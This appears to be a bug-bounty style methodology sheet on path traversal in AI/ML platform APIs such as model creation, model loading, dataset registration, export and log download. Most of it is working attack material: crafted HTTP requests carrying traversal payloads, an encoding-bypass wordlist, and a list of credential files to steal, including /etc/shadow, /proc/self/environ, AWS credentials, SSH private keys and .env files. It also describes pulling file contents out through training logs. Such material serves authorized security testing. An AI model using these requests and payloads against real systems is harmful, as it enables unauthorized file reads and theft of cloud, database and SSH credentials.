# AI/ML Platform Path Traversal

## Overview

AI/ML platforms accepting user URLs/paths for training data ingestion, model loading, dataset references, log retrieval = overlooked traversal surface. Platform resolving against local FS → traverse out of expected dir → arbitrary file read.

Surface broader than traditional web apps: training data load, pre-trained model load, fine-tuning, export/download, log display — each = distinct entry point.

Severity: P2–P3 (arbitrary file read on AI infra, potential cred exfil).

---

## Indicators of Vulnerability

| Signal | Interpretation |
|--------|----------------|
| `No such file or directory: /etc/<name>` in error | Traversal resolving — absolute path confirmed by OS error |
| File contents in training/processing logs | Successful local read via ML pipeline |
| HTTP 200 with stage progression | File opened and consumed |
| HTTP 400/422 generic validation | App-layer validation; try encoding variants |
| Different response size between `../nonexistent` and `../etc/passwd` | Behavioral oracle |
| Verbose Linux/Windows OS error (stack trace, absolute path) | Server-side path resolution confirmed |

---

## Attack Surface

| Feature | Param/Field | Vector |
|---------|-------------|--------|
| Training data ingestion | `path`, `url`, `data_path`, `dataset_url` | Server reads referenced path |
| Model upload metadata | `save_path`, `model_path`, `output_path` | Path controls read/write |
| Dataset upload reference | `dataset_path`, `file_ref` | Server-side ref resolved |
| Export/download | `filename`, `path`, `job_id` | Param locates + serves file |
| Pre-trained model loading | `model_path`, `base_model`, `checkpoint` | Local FS path for weights |
| Log/report download | `log_id`, `job_id`, `log_path` | Job ID/path reads + returns log |
| Jupyter/notebook | Notebook path in URL/API | Direct FS access |
| Telemetry/metrics export | `report_path`, `output_file` | Output path controlled |

---

## Variant 1: Model Creation API `path` Parameter Traversal

```http
POST /api/create_model HTTP/1.1
Host: api.target.example.com
Content-Type: application/json
Authorization: Bearer <token>

{
  "name": "MyModel",
  "path": "/../../../etc/passwd",
  "type": "nlp",
  "size": "small"
}
```

**Error-message oracle:** random garbage → generic 400/404; traversal sequence → verbose OS `FileNotFoundError` with absolute resolved path. Behavioral diff confirms server-side resolution before any file readable.

**Exploit flow:**
1. Submit model creation with `path = "/../../../etc/passwd"`
2. Open job's "View Logs"
3. Training log contains `/etc/passwd` contents

---

## Variant 2: Alternative Surfaces

```http
GET /api/models/export?filename=../../../../etc/shadow HTTP/1.1
Host: api.target.example.com
Authorization: Bearer <token>
```

```http
POST /api/jobs/download_log HTTP/1.1
Content-Type: application/json

{"job_id": "1234", "log_path": "../../../../proc/self/environ"}
```

```http
POST /api/models/load HTTP/1.1
Content-Type: application/json

{"model_path": "../../../../home/ubuntu/.ssh/id_rsa", "quantization": "int8"}
```

```http
POST /api/datasets/register HTTP/1.1
Content-Type: application/json

{"name": "test-dataset", "dataset_path": "../../../../app/config/database.yml"}
```

---

## Validation

### Payload Wordlist

| Payload | Notes |
|---------|-------|
| `/../../../etc/passwd` | Confirms Linux + traversal |
| `/../../../../etc/shadow` | Tests priv level |
| `/../../../proc/self/environ` | Env vars — API keys, cloud creds |
| `/../../../proc/self/cmdline` | Running command + args |
| `%2F..%2F..%2F..%2Fetc%2Fpasswd` | URL-encoded |
| `....//....//....//etc/passwd` | Double-slash mangling |
| `..%252f..%252fetc%252fpasswd` | Double URL-encoded |
| `~/.aws/credentials` | AWS creds |
| `/app/.env` or `/srv/.env` | App env (containerized ML) |
| `/../../../app/config/database.yml` | DB creds |
| `/../../../home/ubuntu/.ssh/id_rsa` | SSH private key |

### High-Value Files on AI Infra

```
/proc/self/environ          # API keys, cloud creds, secrets in env
/proc/self/cmdline          # App server command + working dir
~/.aws/credentials          # AWS access key + secret
/app/.env                   # 12-factor secrets
/etc/passwd                 # Confirms traversal
/app/config/database.yml    # DB credentials
/home/<user>/.ssh/id_rsa    # SSH private key
```

### Tools

- Caido Replay for manual path manipulation + response comparison
- Caido Automate with `directory_traversal.txt` and `traversals-8-deep-exotic-encoding.txt`
- Monitor response length changes — successful reads produce distinct body size

---

## Key Takeaways

1. Training data `path` params = file-read primitives. Any API accepting "load" path = server-side file-open call.
2. Use error-message differentiation as oracle — different error class for traversal vs. non-traversal confirms resolution.
3. Training logs = out-of-band exfil when API doesn't return contents directly.
4. Audit each feature: training ingest, model upload, export/download, log retrieval, pre-trained model.
5. Encoding variants matter: URL-encoding, double-encoding, slash-mangling bypass naive `../` filters.
6. AI infra holds high-value secrets — cloud creds, API keys in env vars, SSH keys.
